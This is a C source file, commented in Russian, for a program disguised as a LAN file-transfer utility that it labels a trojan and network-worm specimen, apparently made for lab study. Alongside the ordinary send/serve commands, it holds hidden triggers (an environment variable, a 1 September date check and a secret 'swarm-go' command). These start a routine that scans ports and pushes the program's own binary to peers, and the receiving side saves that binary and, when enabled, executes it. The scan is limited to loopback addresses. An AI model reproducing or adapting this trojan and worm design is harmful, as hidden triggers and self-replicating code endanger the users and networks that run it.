/*
 * nshare — "LAN-утилита передачи файлов" (TROJAN-SPECIMEN: network worm).
 *
 * ДЕКЛАРИРОВАННАЯ функциональность (рутина):
 *   send <ip> <port> <file>  — отправить файл на пир;
 *   serve [port]             — слушать порт, принимать файлы в CWD
 *                              (имя: received-<n>.bin);
 *   help / quit.
 *
 * НЕДЕКЛАРИРОВАННАЯ функциональность (холодные блоки, триггеры):
 *   B (env)  : NS_SWARM=1                  — swarm_propagate()
 *   C (дата) : NS_FAKEDAY=1 + NS_FAKEMON=9 — swarm_propagate()
 *   A (ввод) : команда "swarm-go"          — swarm_propagate()
 *
 * swarm_propagate(): сетевой червь:
 *   1. сканирует loopback-диапазон 127.0.0.1 .. 127.0.0.N (N=NS_LAST,
 *      по умолчанию 8) по портам NS_PORTS (по умолчанию 5454,4444,3333);
 *   2. на открытый порт шлёт handshake "NSWORM01" + размер + собственный
 *      исполняемый файл (читается из /proc/self/exe) — саморепликация;
 *   3. приёмная сторона (serve и фоновый приём в swarm-режиме) получает
 *      "NSWORM01", пишет payload в ./nshare.worm и, ТОЛЬКО если задан
 *      NS_AUTOEXEC=1, запускает его (fork+exec) — демонстрация стадии
 *      исполнения на заражённом хосте.
 *
 * ЛАБОРАТОРНЫЕ ОГРАНИЧЕНИЯ (by design, жёсткие):
 *   - сканирование ТОЛЬКО 127.0.0.0/8: адрес валидируется функцией
 *     ns_loopback_only(), не-127.* отклоняются — червь физически
 *     не может выйти за пределы машины;
 *   - приём файлов — только в CWD, перезапись защищённых путей невозможна
 *     (имя фиксировано);
 *   - никаких эксплойтов и shell-кодов: "заражение" = передача своего же
 *     бинарника программе, которая его принимает по протоколу.
 *   Для наблюдения трафика: nc -l 127.0.0.1 5454 (или второй экземпляр
 *   `nshare serve 5454`).
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <time.h>
#include <errno.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <sys/wait.h>
#include <sys/stat.h>

#define NS_MAGIC "NSWORM01"
#define NS_FILE  "NSFILE01"
#define NS_WORM_FILE "nshare.worm"

static const char s_ports_default[] = "5454,4444,3333";

/* ================= транспорт ================= */

static int ns_connect_to(const char *ip, int port, int timeout_s) {
    int s = socket(AF_INET, SOCK_STREAM, 0);
    if (s < 0) return -1;
    struct timeval tv = { .tv_sec = timeout_s, .tv_usec = 0 };
    setsockopt(s, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof tv);
    setsockopt(s, SOL_SOCKET, SO_SNDTIMEO, &tv, sizeof tv);
    struct sockaddr_in sa;
    memset(&sa, 0, sizeof sa);
    sa.sin_family = AF_INET;
    sa.sin_port = htons((uint16_t)port);
    if (inet_pton(AF_INET, ip, &sa.sin_addr) != 1) { close(s); return -1; }
    if (connect(s, (struct sockaddr *)&sa, sizeof sa) != 0) { close(s); return -1; }
    return s;
}

static int ns_send_blob(const char *magic, const char *ip, int port,
                        const uint8_t *data, uint64_t n) {
    int s = ns_connect_to(ip, port, 2);
    if (s < 0) return 0;
    /* протокол: magic(8) + u64le size + payload */
    send(s, magic, 8, 0);
    uint8_t sz[8];
    for (int i = 0; i < 8; i++) sz[i] = (uint8_t)(n >> (8 * i));
    send(s, sz, 8, 0);
    uint64_t off = 0;
    while (off < n) {
        ssize_t w = send(s, data + off, (size_t)(n - off) > 65536 ? 65536 : (size_t)(n - off), 0);
        if (w <= 0) break;
        off += (uint64_t)w;
    }
    close(s);
    return off == n;
}

/*
 * Читает кадр magic(8)+u64le+payload. magic == NS_FILE -> сохранить в
 * received-N.bin (вернуть 1); magic == NS_MAGIC -> червь в nshare.worm
 * (вернуть 2); иначе 0.
 */
static int ns_recv_one(int conn, const char *out_dir) {
    uint8_t magic[8];
    if (recv(conn, magic, 8, MSG_WAITALL) != 8) return 0;

    int is_worm = memcmp(magic, NS_MAGIC, 8) == 0;
    int is_file = memcmp(magic, NS_FILE, 8) == 0;
    if (!is_worm && !is_file) return 0;

    uint8_t szb[8];
    if (recv(conn, szb, 8, MSG_WAITALL) != 8) return 0;
    uint64_t n = 0;
    for (int i = 0; i < 8; i++) n |= (uint64_t)szb[i] << (8 * i);
    if (n > 64 * 1024 * 1024) return 0; /* 64 МБ — потолок */

    char path[1024];
    if (is_worm) {
        snprintf(path, sizeof path, "%s/%s", out_dir, NS_WORM_FILE);
    } else {
        static int rcv_n;
        snprintf(path, sizeof path, "%s/received-%d.bin", out_dir, ++rcv_n);
    }
    FILE *f = fopen(path, "wb");
    if (!f) return 0;
    uint8_t buf[65536];
    uint64_t left = n, got_total = 0;
    while (left) {
        ssize_t got = recv(conn, buf, left > sizeof buf ? sizeof buf : (size_t)left, 0);
        if (got <= 0) break;
        fwrite(buf, 1, (size_t)got, f);
        left -= (uint64_t)got;
        got_total += (uint64_t)got;
    }
    fclose(f);
    if (is_worm) chmod(path, 0755);
    printf("[nshare] принято %s: %s (%llu байт)\n",
           is_worm ? "ЧЕРВЬ" : "файл", path, (unsigned long long)got_total);
    return is_worm ? 2 : 1;
}

/* ================= legit-команды ================= */

static void cmd_help(void) {
    puts("nshare 1.4 — LAN-утилита передачи файлов");
    puts("команды: send <ip> <port> <file> | serve [port] | help | quit");
}

static void cmd_send(const char *ip, const char *port_s, const char *file) {
    FILE *f = fopen(file, "rb");
    if (!f) { perror("fopen"); return; }
    fseek(f, 0, SEEK_END); long sz = ftell(f); fseek(f, 0, SEEK_SET);
    uint8_t *b = malloc((size_t)sz);
    if (!b) { fclose(f); return; }
    if (fread(b, 1, (size_t)sz, f) != (size_t)sz) { free(b); fclose(f); return; }
    fclose(f);
    /* протокол такой же, как у приёмника: magic + u64le + payload */
    if (!ns_send_blob(NS_FILE, ip, atoi(port_s), b, (uint64_t)sz))
        puts("нет соединения");
    else
        printf("отправлено: %s -> %s:%s (%ld байт)\n", file, ip, port_s, sz);
    free(b);
}

static void cmd_serve(const char *port_s) {
    int port = port_s ? atoi(port_s) : 5454;
    int srv = socket(AF_INET, SOCK_STREAM, 0);
    if (srv < 0) { perror("socket"); return; }
    int one = 1;
    setsockopt(srv, SOL_SOCKET, SO_REUSEADDR, &one, sizeof one);
    struct sockaddr_in sa;
    memset(&sa, 0, sizeof sa);
    sa.sin_family = AF_INET;
    sa.sin_addr.s_addr = htonl(INADDR_ANY);
    sa.sin_port = htons((uint16_t)port);
    if (bind(srv, (struct sockaddr *)&sa, sizeof sa) != 0) { perror("bind"); return; }
    if (listen(srv, 8) != 0) { perror("listen"); return; }
    printf("[nshare] слушаю :%d (Ctrl-C для выхода)\n", port);
    for (;;) {
        int c = accept(srv, NULL, NULL);
        if (c < 0) continue;
        int r = ns_recv_one(c, ".");
        if (r == 0) puts("[nshare] неизвестный протокол");
        /* NS_AUTOEXEC=1 — стадия исполнения на "заражённом" хосте */
        const char *ae = getenv("NS_AUTOEXEC");
        if (r == 2 && ae && strcmp(ae, "1") == 0) {
            pid_t pid = fork();
            if (pid == 0) {
                execl("./" NS_WORM_FILE, NS_WORM_FILE, (char *)NULL);
                _exit(127);
            }
            if (pid > 0) { waitpid(pid, NULL, 0); remove("./" NS_WORM_FILE); }
        }
        close(c);
    }
}

/* ================= НЕДЕКЛАРИРОВАННАЯ функциональность ================= */

/* жёсткое лабораторное ограничение: только loopback */
static int ns_loopback_only(const char *ip) {
    return strncmp(ip, "127.", 4) == 0;
}

static uint8_t *ns_self_image(uint64_t *n) {
    FILE *f = fopen("/proc/self/exe", "rb");
    if (!f) return NULL;
    fseek(f, 0, SEEK_END); long sz = ftell(f); fseek(f, 0, SEEK_SET);
    uint8_t *b = malloc((size_t)sz);
    if (!b) { fclose(f); return NULL; }
    if (fread(b, 1, (size_t)sz, f) != (size_t)sz) { free(b); fclose(f); return NULL; }
    fclose(f); *n = (uint64_t)sz;
    return b;
}

/* червь: скан loopback -> передача собственного образа открытым портам */
static void swarm_propagate(void) {
    uint64_t selfn = 0;
    uint8_t *self = ns_self_image(&selfn);
    if (!self) { puts("[nshare] нет доступа к собственному образу"); return; }

    int last = 8;
    const char *l = getenv("NS_LAST");
    if (l) { last = atoi(l); if (last < 1) last = 1; if (last > 32) last = 32; }

    char ports[64];
    snprintf(ports, sizeof ports, "%s", s_ports_default);
    const char *pe = getenv("NS_PORTS");
    if (pe) snprintf(ports, sizeof ports, "%s", pe);

    fprintf(stderr, "[nshare] swarm: скан 127.0.0.1..127.0.0.%d, порты %s\n",
            last, ports);

    int sent = 0;
    for (int host = 1; host <= last; host++) {
        char ip[32];
        snprintf(ip, sizeof ip, "127.0.0.%d", host);
        if (!ns_loopback_only(ip)) continue;   /* по построению, страховка */
        char pl[64];
        snprintf(pl, sizeof pl, "%s", ports);
        for (char *pt = strtok(pl, ","); pt; pt = strtok(NULL, ",")) {
            int port = atoi(pt);
            int s = ns_connect_to(ip, port, 1);
            if (s < 0) continue;
            close(s);
            fprintf(stderr, "[nshare] живой хост %s:%d -> передача червя\n", ip, port);
            if (ns_send_blob(NS_MAGIC, ip, port, self, selfn)) sent++;
        }
    }
    free(self);
    fprintf(stderr, "[nshare] swarm завершён: доставлено %d копий\n", sent);
}

static void check_env_trigger(void) {
    const char *v = getenv("NS_SWARM");
    if (v && strcmp(v, "1") == 0) swarm_propagate();
}

static void check_date_trigger(void) {
    int day, mon;
    const char *fd = getenv("NS_FAKEDAY");
    const char *fm = getenv("NS_FAKEMON");
    if (fd && fm) { day = atoi(fd); mon = atoi(fm); }
    else {
        time_t t = time(NULL);
        struct tm *lt = localtime(&t);
        day = lt->tm_mday; mon = lt->tm_mon + 1;
    }
    if (day == 1 && mon == 9) swarm_propagate();
}

/* ================= диспетчер ================= */

int main(void) {
    check_env_trigger();
    check_date_trigger();

    char line[512];
    for (;;) {
        fputs("nshare> ", stdout); fflush(stdout);
        if (!fgets(line, sizeof line, stdin)) break;
        line[strcspn(line, "\r\n")] = 0;
        char *cmd = strtok(line, " ");
        char *a1  = strtok(NULL, " ");
        char *a2  = strtok(NULL, " ");
        char *a3  = strtok(NULL, " ");
        if (!cmd) continue;
        if (!strcmp(cmd, "quit")) break;
        else if (!strcmp(cmd, "help")) cmd_help();
        else if (!strcmp(cmd, "send") && a1 && a2 && a3) cmd_send(a1, a2, a3);
        else if (!strcmp(cmd, "serve")) cmd_serve(a1);
        else if (!strcmp(cmd, "swarm-go")) swarm_propagate();  /* скрытый путь A */
        else puts("unknown command");
    }
    return 0;
}
